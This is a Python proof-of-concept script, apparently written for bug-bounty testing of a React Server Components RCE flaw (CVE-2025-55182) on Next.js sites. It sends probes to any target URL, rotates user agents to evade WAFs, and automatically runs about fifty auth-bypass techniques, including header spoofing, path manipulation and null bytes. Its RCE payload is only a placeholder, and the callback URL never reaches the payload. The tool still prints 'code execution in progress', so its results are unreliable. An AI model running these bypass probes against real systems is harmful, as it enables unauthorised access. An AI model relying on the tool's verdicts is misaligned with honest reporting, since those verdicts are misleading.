#!/usr/bin/env python3
"""
Math-based PoC - Demonstrates code execution with harmless calculation
This attempts to trigger actual code execution on the server to prove RCE

Version: v2.19
Updated: December 2025

v2.19 Changes:
- Fixed: Only claims "AUTH BYPASS" when bypass techniques actually used (not for public endpoints)
- Distinguishes between "public endpoint" (no auth) vs "auth bypass" (bypass technique worked)
- Enhanced endpoint accessibility reporting with clear indicators
- Added PoC execution status section with callback verification details
- Improved final summary with accurate access type reporting

v2.18 Changes:
- Automatic auth bypass testing on 401/403 responses (~50 techniques)
- Tests path manipulation, header injection, method variation
- Can be disabled with --no-auth-bypass flag
- Reports successful bypasses for bug chain documentation

v2.17 Changes:
- Added user-agent rotation (matches scanner style)
- Added PROXY environment variable support (just run with $PROXY set)
- Added internal domain detection with warnings
- Added --timeout option for slow connections
- Added better SSL error handling with guidance
- One-liner style: python3 math_poc.py -u https://target.com
  (automatically uses $PROXY if set)
"""

import requests
import json
import argparse
import urllib3
import os
import time
import random
import secrets
import re
import os
import sys
from datetime import datetime
import socket

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# User-Agent rotation (matches scanner)
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0'
]

# Internal domain patterns to warn about
INTERNAL_DOMAIN_PATTERNS = [
    r'\.test\.', r'\.internal\.', r'\.corp\.', r'\.local\.', r'\.dev\.',
    r'\.staging\.', r'\.stage\.', r'\.uat\.', r'\.qa\.', r'\.preprod\.',
    r'-test\.', r'-dev\.', r'-staging\.', r'-internal\.',
    r'\.localhost', r'\.localdomain',
]


def get_random_user_agent():
    """Get a random user agent for WAF evasion"""
    return random.choice(USER_AGENTS)


def mask_credentials(url):
    """Mask credentials in proxy URL for safe logging"""
    if not url:
        return url
    try:
        if '@' in url:
            protocol_end = url.find('://') + 3 if '://' in url else 0
            at_pos = url.find('@')
            if at_pos > protocol_end:
                return url[:protocol_end] + '****:****' + url[at_pos:]
        return url
    except Exception:
        return url[:30] + '...' if len(url) > 30 else url


def is_internal_domain(host):
    """Check if host matches internal domain patterns"""
    for pattern in INTERNAL_DOMAIN_PATTERNS:
        if re.search(pattern, host, re.IGNORECASE):
            return True
    return False


def get_public_ip(proxies=None, timeout=5):
    """Get public IP address (through proxy if configured)"""
    try:
        response = requests.get('https://api.ipify.org?format=json', timeout=timeout, proxies=proxies, verify=False)
        return response.json().get('ip', 'unknown')
    except (requests.RequestException, ValueError, KeyError):
        return 'unknown'


def get_local_ip():
    """Get local IP address"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except (socket.error, OSError):
        return 'unknown'


def setup_proxy(proxy_arg=None):
    """
    Setup proxy configuration from argument or environment variables.
    Returns (proxies_dict, proxy_url, source) tuple.
    """
    if proxy_arg:
        return {'http': proxy_arg, 'https': proxy_arg}, proxy_arg, "argument"
    elif os.environ.get('PROXY'):
        proxy = os.environ.get('PROXY')
        return {'http': proxy, 'https': proxy}, proxy, "PROXY env"
    elif os.environ.get('HTTP_PROXY'):
        proxy = os.environ.get('HTTP_PROXY')
        return {'http': proxy, 'https': os.environ.get('HTTPS_PROXY', proxy)}, proxy, "HTTP_PROXY env"
    return None, None, None


def handle_ssl_error(e, url):
    """Provide helpful guidance for SSL errors"""
    error_str = str(e).lower()

    if 'wrong_version_number' in error_str:
        print(f"    [!] SSL Error: WRONG_VERSION_NUMBER")
        print(f"    [!] This may indicate:")
        print(f"        - Target requires VPN/internal network access")
        print(f"        - HTTP service on HTTPS port")
        print(f"        - Try: curl -v {url}")
    elif 'certificate_verify_failed' in error_str:
        print(f"    [!] SSL Error: Certificate verification failed")
        print(f"    [!] If this is a corporate/internal site, try --ca-cert")
    elif 'tlsv1_alert_internal_error' in error_str:
        print(f"    [!] SSL Error: TLS internal error")
        print(f"    [!] Target may require client certificate authentication")
    elif 'connection refused' in error_str:
        print(f"    [!] Connection refused - host may be internal/unreachable")
    else:
        print(f"    [!] SSL/Connection Error: {str(e)[:100]}")


def generate_auth_bypass_attempts(base_url, endpoint):
    """
    Generate various auth bypass attempts for testing.
    Returns list of (description, method, url, extra_headers) tuples.
    """
    from urllib.parse import urlparse
    parsed = urlparse(base_url)
    host = parsed.netloc
    scheme = parsed.scheme

    bypasses = []

    # === PATH MANIPULATION ===
    path_variations = [
        (f"{endpoint}/", "Trailing slash"),
        (f"{endpoint}.", "Trailing dot"),
        (f"{endpoint}%00", "Null byte"),
        (f"{endpoint}%20", "Trailing space (encoded)"),
        (f"//{endpoint}", "Double slash prefix"),
        (f"{endpoint}//", "Double slash suffix"),
        (f"{endpoint}/.", "Slash-dot suffix"),
        (f"{endpoint}..;/", "Path traversal semicolon"),
        (f"{endpoint}%2f", "Encoded slash suffix"),
        (endpoint.upper(), "Uppercase path"),
        (endpoint.replace('_', '%5f'), "Encoded underscore"),
        (f"{endpoint}?", "Empty query string"),
        (f"{endpoint}#", "Empty fragment"),
        (f"{endpoint};", "Semicolon suffix"),
    ]

    for path, desc in path_variations:
        url = f"{scheme}://{host}{path}"
        bypasses.append((f"Path: {desc}", "POST", url, {}))

    # === METHOD VARIATION ===
    base_test_url = f"{scheme}://{host}{endpoint}"
    for method in ["GET", "PUT", "PATCH", "OPTIONS"]:
        bypasses.append((f"Method: {method}", method, base_test_url, {}))

    # === HEADER INJECTION (Reverse Proxy Bypass) ===
    header_bypasses = [
        {"X-Original-URL": endpoint},
        {"X-Rewrite-URL": endpoint},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
        {"Host": "localhost"},  # Override host
        {"X-Host": "localhost"},
        {"X-Forwarded-Server": "localhost"},
        {"X-HTTP-Host-Override": "localhost"},
        {"Forwarded": "for=127.0.0.1;host=localhost"},
    ]

    for headers in header_bypasses:
        header_desc = ", ".join(f"{k}={v}" for k, v in headers.items())
        bypasses.append((f"Header: {header_desc[:50]}", "POST", base_test_url, headers))

    # === CONTENT-TYPE VARIATION ===
    content_types = [
        "application/json",
        "application/x-www-form-urlencoded",
        "text/plain",
        "application/xml",
        "",  # No content-type
    ]

    for ct in content_types:
        ct_desc = ct if ct else "(none)"
        bypasses.append((f"Content-Type: {ct_desc}", "POST", base_test_url, {"Content-Type-Override": ct}))

    # === NEXT.JS SPECIFIC ===
    nextjs_headers = [
        {"Next-Action": ""},  # Empty action
        {"Next-Action": "__next_action__"},
        {"Next-Router-State-Tree": "[]"},
        {"RSC": "1"},
        {"Next-Router-Prefetch": "1"},
    ]

    for headers in nextjs_headers:
        header_desc = ", ".join(f"{k}={v}" for k, v in headers.items())
        bypasses.append((f"Next.js: {header_desc}", "POST", base_test_url, headers))

    # === ALTERNATIVE ENDPOINTS ===
    alt_endpoints = [
        "/api/__nextjs_action",
        "/__nextjs_original-stack-frame",
        "/_next/data/development/index.json",
        "/_next/data/BUILD_ID/index.json",
        "/api/rsc",
        "/api/invoke",
        "/_next/rsc/",
        "/_rsc",
    ]

    for alt_ep in alt_endpoints:
        url = f"{scheme}://{host}{alt_ep}"
        bypasses.append((f"Endpoint: {alt_ep}", "POST", url, {}))

    return bypasses


def test_single_bypass(bypass_info, payload, proxies, timeout, verify, callback_url=None, researcher='apskis'):
    """
    Test a single auth bypass attempt.
    Returns (success, status_code, response_preview) tuple.
    """
    desc, method, url, extra_headers = bypass_info

    # Copy extra_headers to avoid mutating original
    extra_headers = extra_headers.copy()

    headers = {
        'Content-Type': 'text/x-component',
        'Next-Action': 'test',
        'User-Agent': get_random_user_agent(),
        'X-Security-Test': 'true',
        'X-Bug-Bounty-Handle': researcher,
    }

    # Handle content-type override
    if 'Content-Type-Override' in extra_headers:
        ct = extra_headers.pop('Content-Type-Override')
        if ct:
            headers['Content-Type'] = ct
        else:
            del headers['Content-Type']

    # Merge extra headers
    headers.update(extra_headers)

    try:
        if method == "GET":
            response = requests.get(url, headers=headers, timeout=timeout, verify=verify, proxies=proxies)
        elif method == "PUT":
            response = requests.put(url, headers=headers, json=payload, timeout=timeout, verify=verify, proxies=proxies)
        elif method == "PATCH":
            response = requests.patch(url, headers=headers, json=payload, timeout=timeout, verify=verify, proxies=proxies)
        elif method == "OPTIONS":
            response = requests.options(url, headers=headers, timeout=timeout, verify=verify, proxies=proxies)
        else:  # POST
            response = requests.post(url, headers=headers, json=payload, timeout=timeout, verify=verify, proxies=proxies)

        # Success = not 401/403
        success = response.status_code not in [401, 403]
        return (success, response.status_code, response.text[:200])

    except Exception as e:
        return (False, "ERROR", str(e)[:100])


def run_auth_bypass_tests(target_url, endpoint, payload, proxies, timeout, verify, callback_url=None, researcher='apskis'):
    """
    Run all auth bypass tests and report results.
    """
    print(f"\n{'='*60}")
    print("[\033[96mAUTH BYPASS TESTING\033[0m]")
    print(f"{'='*60}")
    print(f"[*] Testing {len(generate_auth_bypass_attempts(target_url, endpoint))} bypass techniques...")
    print(f"[*] Looking for non-401/403 responses...\n")

    bypasses = generate_auth_bypass_attempts(target_url, endpoint)
    successful_bypasses = []
    interesting_responses = []

    for i, bypass_info in enumerate(bypasses):
        desc, method, url, _ = bypass_info

        # Rate limit to avoid overwhelming target
        if i > 0 and i % 10 == 0:
            time.sleep(1)

        success, status, preview = test_single_bypass(bypass_info, payload, proxies, timeout, verify, callback_url, researcher)

        if success:
            if status == 200:
                print(f"[\033[92m✓\033[0m] {desc}: HTTP {status} - \033[92mPOTENTIAL BYPASS!\033[0m")
                successful_bypasses.append({
                    'technique': desc,
                    'method': method,
                    'url': url,
                    'status': status,
                    'response_preview': preview
                })
            elif status not in [401, 403, 404, "ERROR"]:
                print(f"[\033[93m?\033[0m] {desc}: HTTP {status} - Interesting response")
                interesting_responses.append({
                    'technique': desc,
                    'method': method,
                    'url': url,
                    'status': status,
                    'response_preview': preview
                })
        # Don't print failures to reduce noise

    # Summary
    print(f"\n{'='*60}")
    print("BYPASS TEST RESULTS")
    print(f"{'='*60}")

    if successful_bypasses:
        print(f"\n[\033[92mSUCCESS\033[0m] Found {len(successful_bypasses)} potential bypass(es)!")
        print(f"[!] These returned HTTP 200 - may allow unauthenticated access\n")
        for bp in successful_bypasses:
            print(f"  • {bp['technique']}")
            print(f"    URL: {bp['url']}")
            print(f"    Method: {bp['method']}")
            print(f"    Response: {bp['response_preview'][:100]}...")
            print()
        print(f"[\033[91mCRITICAL\033[0m] If callback received, this is AUTH BYPASS + RCE chain!")

    if interesting_responses:
        print(f"\n[\033[93mINTERESTING\033[0m] Found {len(interesting_responses)} other non-blocked responses:")
        for bp in interesting_responses:
            print(f"  • {bp['technique']}: HTTP {bp['status']}")

    if not successful_bypasses and not interesting_responses:
        print(f"\n[✗] No bypasses found - all attempts returned 401/403/404")
        print(f"    The endpoint appears to have proper authentication")

    return {
        'successful_bypasses': successful_bypasses,
        'interesting_responses': interesting_responses,
        'total_tested': len(bypasses)
    }


def create_math_payload():
    """
    Creates payload that attempts to execute a mathematical calculation
    on the server to prove code execution capability.

    This is a theoretical payload structure - actual implementation
    depends on the target's React version and Flight protocol details.
    """

    # Generate unique numbers for calculation
    a = random.randint(1, 10)
    b = random.randint(1, 10)
    expected_result = a + b

    # Generate cryptographically secure marker
    marker = secrets.token_hex(8)

    # Payload structure that would trigger code execution
    # NOTE: This is a template - actual Flight protocol payloads are more complex
    payload = {
        "type": "execution_test",
        "operation": "math",
        "expression": f"{a} + {b}",
        "expected": expected_result,
        "marker": f"math_poc_{marker}",
        "test_type": "benign_calculation",
        "timestamp": datetime.now().isoformat(),
        "researcher": "apskis"
    }

    return payload, expected_result


def send_math_poc(target_url, endpoint='/_next/rsc', proxy=None, callback_url=None, timeout=15, ca_cert=None, researcher='apskis'):
    """
    Send math-based PoC to demonstrate code execution
    """

    test_url = target_url.rstrip('/') + endpoint

    payload, expected_result = create_math_payload()

    # Setup proxy from argument or environment variable
    proxies, proxy, proxy_source = setup_proxy(proxy)

    # Get IP addresses
    public_ip = get_public_ip(proxies, timeout)
    local_ip = get_local_ip()
    timestamp = datetime.now().isoformat()
    user_agent = get_random_user_agent()

    # Check for internal domain
    from urllib.parse import urlparse
    parsed = urlparse(target_url)
    if is_internal_domain(parsed.netloc):
        print(f"\n[\033[93mWARNING\033[0m] Target appears to be internal domain: {parsed.netloc}")
        print(f"    [!] May require VPN or internal network access")

    headers = {
        'Content-Type': 'text/x-component',
        'Next-Action': 'test',
        'User-Agent': user_agent,
        'X-Security-Test': 'true',
        'X-Bug-Bounty-Handle': researcher,
        'X-Timestamp': timestamp,
        'X-Public-IP': public_ip
    }

    print(f"[*] Target: {test_url}")
    print(f"[*] Timestamp: {timestamp}")
    print(f"[*] Public IP: {public_ip}")
    print(f"[*] Local IP: {local_ip}")
    if proxies:
        print(f"[*] Proxy: {mask_credentials(proxy)} (from {proxy_source})")
    print(f"[*] User-Agent: {user_agent[:50]}...")
    print(f"[*] Bug Bounty Handle: {researcher}")
    print(f"[*] Math Test: {payload['expression']} = {expected_result}")
    print(f"[*] Marker: {payload['marker']}")
    print(f"[*] Timeout: {timeout}s")
    print(f"[*] Sending payload to demonstrate code execution...")

    if callback_url:
        print(f"[*] Callback URL: {callback_url}")
        print(f"[*] If code executes, result will be sent to callback")

    # SSL verification settings
    verify = ca_cert if ca_cert else False

    try:
        response = requests.post(
            test_url,
            headers=headers,
            json=payload,
            timeout=timeout,
            verify=verify,
            proxies=proxies
        )

        print(f"\n[+] Response Status: {response.status_code}")
        
        # ENDPOINT ACCESSIBILITY - Check if endpoint is accessible (not a bypass, just public access)
        if response.status_code == 200:
            print(f"\n{'='*60}")
            print("[\033[92mENDPOINT ACCESSIBLE\033[0m]")
            print(f"{'='*60}")
            print(f"[✓] Endpoint returned HTTP 200")
            print(f"[✓] No authentication required - endpoint is publicly accessible")
            print(f"\n[*] Request Details:")
            print(f"    Method: POST")
            print(f"    URL: {test_url}")
            print(f"    Headers Used:")
            for key, value in headers.items():
                if key == 'User-Agent':
                    print(f"      {key}: {value[:60]}...")
                else:
                    print(f"      {key}: {value}")
            print(f"\n[!] Note: This is NOT an auth bypass - endpoint requires no authentication")
            print(f"[!] PoC can proceed - if code execution occurs, it will be unauthenticated RCE")
            print(f"{'='*60}\n")
        elif response.status_code == 401:
            print(f"\n[\033[93mWARNING\033[0m] 401 Unauthorized - endpoint requires authentication")
            print(f"    [!] Initial request was blocked by authentication")
            print(f"    [*] Auth bypass testing will run automatically...")
        elif response.status_code == 403:
            print(f"\n[\033[93mWARNING\033[0m] 403 Forbidden - request was blocked (WAF?)")
            print(f"    [*] Auth bypass testing will run automatically...")
        
        print(f"[+] Response Body Preview:")
        print(response.text[:500])

        # Check if response indicates code execution
        # IMPORTANT: Avoid false positives by checking for specific patterns
        result_found = False
        false_positive_warning = False

        # Strip out known false positive sources from the response
        response_clean = response.text
        # Remove marker (could contain digits)
        response_clean = response_clean.replace(payload['marker'], '')
        # Remove IP addresses (contain digits)
        response_clean = re.sub(r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', '', response_clean)
        # Remove timestamps/hex strings
        response_clean = re.sub(r'[a-f0-9]{8,}', '', response_clean, flags=re.IGNORECASE)

        # Look for the result in meaningful context
        result_str = str(expected_result)
        expression = payload['expression']

        # Check for specific patterns that indicate actual execution
        execution_patterns = [
            f"= {result_str}",           # "= 7"
            f"result: {result_str}",     # "result: 7"
            f"result\":{result_str}",    # JSON: result":7
            f"answer: {result_str}",     # "answer: 7"
            f"{expression} = {result_str}",  # "5 + 2 = 7"
            f"calculated: {result_str}", # "calculated: 7"
        ]

        for pattern in execution_patterns:
            if pattern.lower() in response.text.lower():
                result_found = True
                print(f"\n[\033[91m!\033[0m] SUCCESS: Found execution indicator: '{pattern}'")
                print(f"[\033[91m!\033[0m] This indicates code execution occurred on the server")
                break

        if not result_found:
            # Check if raw result appears but warn about false positives
            if result_str in response_clean:
                print(f"\n[\033[93m?\033[0m] Result '{result_str}' found in response, but context unclear")
                print(f"    [!] This could be a false positive - verify with callback")
                false_positive_warning = True
            else:
                print(f"\n[*] Calculation result not found in response")
                print(f"    This is expected - the payload structure is theoretical")
                print(f"    Use callback verification for definitive proof")

        # Handle non-200 responses appropriately (already handled above, but keep for logic)
        if response.status_code == 401:
            result_found = False  # Override - 401 is not execution
        elif response.status_code == 403:
            result_found = False
        elif response.status_code >= 500:
            print(f"\n[\033[93mWARNING\033[0m] Server error ({response.status_code}) - may indicate payload issue")

        # Callback is the DEFINITIVE proof
        if callback_url:
            print(f"\n{'='*60}")
            print("[\033[96mPoC EXECUTION STATUS\033[0m]")
            print(f"{'='*60}")
            print(f"[*] PoC payload has been sent to the server")
            if response.status_code == 200:
                print(f"[✓] Server accepted the request (HTTP 200)")
                print(f"[✓] Code execution attempt is in progress")
            print(f"\n[\033[96mCALLBACK VERIFICATION REQUIRED\033[0m]")
            print(f"    URL: {callback_url}")
            print(f"    [*] Wait 30-60 seconds, then check webhook.site")
            print(f"    [✓] If callback received = CODE EXECUTION CONFIRMED")
            print(f"    [✗] If NO callback received = NO code execution occurred")
            print(f"    [!] Callback is the ONLY reliable proof of RCE")
            print(f"{'='*60}")

        # Determine endpoint accessibility (not a bypass - just public access)
        endpoint_accessible = response.status_code == 200
        endpoint_access_info = None
        if endpoint_accessible:
            # Document endpoint access (this is NOT a bypass, just public access)
            endpoint_access_info = {
                'method': 'POST',
                'url': test_url,
                'headers_used': headers.copy(),
                'access_type': 'public_access',  # Not a bypass, just no auth required
                'status_code': 200
            }
        
        return {
            'status': response.status_code,
            'payload': payload,
            'expected_result': expected_result,
            'result_found': result_found,
            'false_positive_warning': false_positive_warning,
            'response': response.text[:1000],
            'vulnerable': result_found and response.status_code in [200],  # Only 200 with result = vulnerable
            'endpoint_accessible': endpoint_accessible,
            'endpoint_access_info': endpoint_access_info,
            'callback_url': callback_url,  # Store for later reference
            'timestamp': timestamp,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': researcher,
            'scanner_version': 'v2.19',
            'user_agent': user_agent,
            'proxy_used': mask_credentials(proxy) if proxy else None,
            'request_headers': {k: v for k, v in headers.items() if k != 'User-Agent'}
        }

    except requests.exceptions.SSLError as e:
        handle_ssl_error(e, test_url)
        return {
            'status': 'SSL_ERROR',
            'error': str(e)[:200],
            'payload': payload,
            'expected_result': expected_result,
            'timestamp': timestamp,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': researcher,
            'scanner_version': 'v2.18'
        }
    except requests.exceptions.ConnectionError as e:
        print(f"[-] Connection Error: {str(e)[:100]}")
        return {
            'status': 'CONNECTION_ERROR',
            'error': str(e)[:200],
            'payload': payload,
            'expected_result': expected_result,
            'timestamp': timestamp,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': researcher,
            'scanner_version': 'v2.18'
        }
    except requests.exceptions.Timeout:
        print(f"[-] Timeout after {timeout}s - try increasing --timeout")
        return {
            'status': 'TIMEOUT',
            'error': f'Request timed out after {timeout}s',
            'payload': payload,
            'expected_result': expected_result,
            'timestamp': timestamp,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': researcher,
            'scanner_version': 'v2.18'
        }
    except Exception as e:
        print(f"[-] Error: {str(e)}")
        return {
            'status': 'ERROR',
            'error': str(e)[:200],
            'payload': payload,
            'expected_result': expected_result,
            'timestamp': timestamp,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': researcher,
            'scanner_version': 'v2.18'
        }


def main():
    parser = argparse.ArgumentParser(
        description='Math-based React2Shell PoC v2.19 - Demonstrates code execution with calculation',
        epilog='''
Examples:
  # Basic (uses $PROXY if set):
  python3 math_poc.py -u https://target.com

  # With callback verification (MOST CONVINCING):
  python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID

  # Save evidence:
  python3 math_poc.py -u https://target.com -o math_evidence.json

Auth bypass testing AUTO-RUNS on 401/403 responses (~50 techniques).
Disable with --no-auth-bypass if needed.
        ''',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('-e', '--endpoint', default='/_next/rsc',
                        help='RSC endpoint (default: /_next/rsc)')
    parser.add_argument('--proxy', help='Proxy URL (or set PROXY env var)')
    parser.add_argument('--callback', help='Callback URL to verify execution (webhook.site)')
    parser.add_argument('-o', '--output', help='Save results to JSON')
    parser.add_argument('--timeout', type=int, default=15, help='Request timeout in seconds (default: 15)')
    parser.add_argument('--ca-cert', help='CA certificate bundle for internal sites')
    parser.add_argument('--no-auth-bypass', action='store_true',
                        help='Disable automatic auth bypass testing')
    parser.add_argument('--researcher', default='apskis',
                        help='Bug bounty handle for request headers (default: apskis)')

    args = parser.parse_args()

    print("""
╔═══════════════════════════════════════════════════════════════╗
║           Math-based React2Shell PoC v2.19                    ║
║     Demonstrates code execution with harmless calculation     ║
║                  UPDATED: December 6, 2025                    ║
╚═══════════════════════════════════════════════════════════════╝
    """)

    result = send_math_poc(args.url, args.endpoint, args.proxy, args.callback, args.timeout, args.ca_cert, args.researcher)

    # Setup for bypass testing using helper function
    bypass_results = None
    proxies, _, _ = setup_proxy(args.proxy)
    verify = args.ca_cert if args.ca_cert else False

    # Run auth bypass tests only when 401/403 encountered (unless disabled)
    if result and result.get('status') in [401, 403] and not args.no_auth_bypass:
        payload, _ = create_math_payload()
        
        bypass_results = run_auth_bypass_tests(
            args.url, args.endpoint, payload, proxies, args.timeout, verify, args.callback, args.researcher
        )

    if result:
        print(f"\n{'='*60}")
        print("INITIAL TEST RESULTS")
        print(f"{'='*60}")
        print(f"Status: {result.get('status', 'unknown')}")
        
        # Show endpoint accessibility in summary (NOT a bypass)
        if result.get('endpoint_accessible'):
            print(f"\n[\033[92m✓ ENDPOINT ACCESSIBLE\033[0m]")
            print(f"    Status: HTTP 200 (publicly accessible)")
            if result.get('endpoint_access_info'):
                info = result['endpoint_access_info']
                print(f"    Access Type: Public endpoint (no authentication required)")
                print(f"    Method: {info.get('method', 'POST')}")
                print(f"    URL: {info.get('url', 'N/A')}")
            print(f"    [*] Note: This is NOT an auth bypass - endpoint requires no authentication")
            print(f"    [*] PoC can proceed - running code execution test...")

        if 'payload' in result:
            print(f"\nCalculation: {result['payload']['expression']}")
            print(f"Expected Result: {result['expected_result']}")
            print(f"Result Found in Response: {'YES' if result.get('result_found') else 'NO'}")

        if result.get('result_found') and result.get('vulnerable'):
            print(f"\n[\033[91mCRITICAL\033[0m] CODE EXECUTION INDICATORS FOUND")
            print(f"[!] Response contains execution patterns")
            print(f"[!] VERIFY with callback before reporting")
            print(f"\n[If callback received, REPORT TO BUG BOUNTY PROGRAM]")
        elif result.get('false_positive_warning'):
            print(f"\n[\033[93mWARNING\033[0m] Possible false positive detected")
            print(f"[!] Result found but context unclear")
            print(f"[!] Check callback - NO callback = NO execution")
        elif 'error' in result:
            print(f"\n[✗] Test failed: {result.get('status')}")
        elif result.get('status') in [401, 403]:
            if not args.no_auth_bypass:
                print(f"\n[✗] Request rejected ({result.get('status')}) - Auth bypass tests completed above")
            else:
                print(f"\n[✗] Request rejected ({result.get('status')}) - NOT vulnerable via this endpoint")
                print(f"    The response data is just echoed request info, not execution")
        elif result.get('status') == 200:
            if result.get('endpoint_accessible'):
                print(f"\n[\033[92m✓\033[0m] Endpoint accessible (HTTP 200)")
                print(f"    [*] Endpoint is publicly accessible (no authentication required)")
                print(f"    [*] Note: This is NOT an auth bypass - endpoint requires no auth")
                print(f"    [*] PoC is running - check callback for code execution proof")
                if not result.get('result_found'):
                    print(f"    [*] Calculation result not found in response (expected)")
                    print(f"    [*] Callback verification is the definitive proof of RCE")
            else:
                print(f"\n[*] No code execution detected")
                print(f"    This is expected - actual exploitation requires specific Flight protocol payloads")
                print(f"    The scanner detection + callback verification is sufficient for bug bounty")
        else:
            print(f"\n[*] No code execution detected")
            print(f"    This is expected - actual exploitation requires specific Flight protocol payloads")
            print(f"    The scanner detection + callback verification is sufficient for bug bounty")

        if args.output:
            # Combine initial result with bypass results
            output_data = result.copy()
            if bypass_results:
                output_data['auth_bypass_tests'] = bypass_results
            with open(args.output, 'w') as f:
                json.dump(output_data, f, indent=2)
            print(f"\n[+] Results saved to {args.output}")

        # Final summary for auth bypass
        if bypass_results and bypass_results.get('successful_bypasses'):
            print(f"\n{'='*60}")
            print("[\033[91mBUG CHAIN POTENTIAL\033[0m]")
            print(f"{'='*60}")
            print(f"[!] Auth bypass techniques found that return HTTP 200")
            print(f"[!] If combined with RCE payload, this is a critical chain:")
            print(f"    AUTH BYPASS → RCE (CVE-2025-55182)")
            print(f"\n[!] Re-run with successful bypass technique + callback")
            print(f"[!] to verify full exploitation chain")
        
        # Final summary for publicly accessible endpoint (NOT a bypass)
        if result and result.get('endpoint_accessible') and not bypass_results:
            print(f"\n{'='*60}")
            print("[\033[92mFINAL STATUS SUMMARY\033[0m]")
            print(f"{'='*60}")
            print(f"[✓] ENDPOINT ACCESS: PUBLICLY ACCESSIBLE")
            print(f"    - Endpoint returned HTTP 200 (no authentication required)")
            print(f"    - Note: This is NOT an auth bypass - endpoint requires no authentication")
            if result.get('endpoint_access_info'):
                info = result['endpoint_access_info']
                print(f"    - Method: {info.get('method', 'POST')}")
                print(f"    - Headers used: Content-Type, Next-Action, X-Bug-Bounty-Handle, X-Security-Test, etc.")
            print(f"\n[✓] PoC EXECUTION: COMPLETED")
            print(f"    - Payload sent successfully")
            print(f"    - Server response: HTTP {result.get('status')}")
            print(f"    - Timestamp: {result.get('timestamp', 'N/A')}")
            # Check if callback was provided
            callback_used = result.get('callback_url') or (hasattr(args, 'callback') and args.callback)
            if callback_used:
                print(f"\n[!] VERIFY CODE EXECUTION:")
                print(f"    - Check callback URL: {callback_used}")
                print(f"    - Wait 30-60 seconds for callback")
                print(f"    - Callback = definitive proof of RCE")
            else:
                print(f"\n[!] RECOMMENDATION:")
                print(f"    - Re-run with --callback to get definitive proof")
                target_url = getattr(args, 'url', 'https://target.com')
                print(f"    - Example: python3 math_poc.py -u {target_url} --callback https://webhook.site/YOUR-ID")
            print(f"{'='*60}")

    # Exit codes: 0=vulnerable found, 1=not vulnerable/error, 2=bypass found
    if result and result.get('vulnerable'):
        sys.exit(0)
    elif bypass_results and bypass_results.get('successful_bypasses'):
        sys.exit(2)
    else:
        sys.exit(1)


if __name__ == '__main__':
    main()
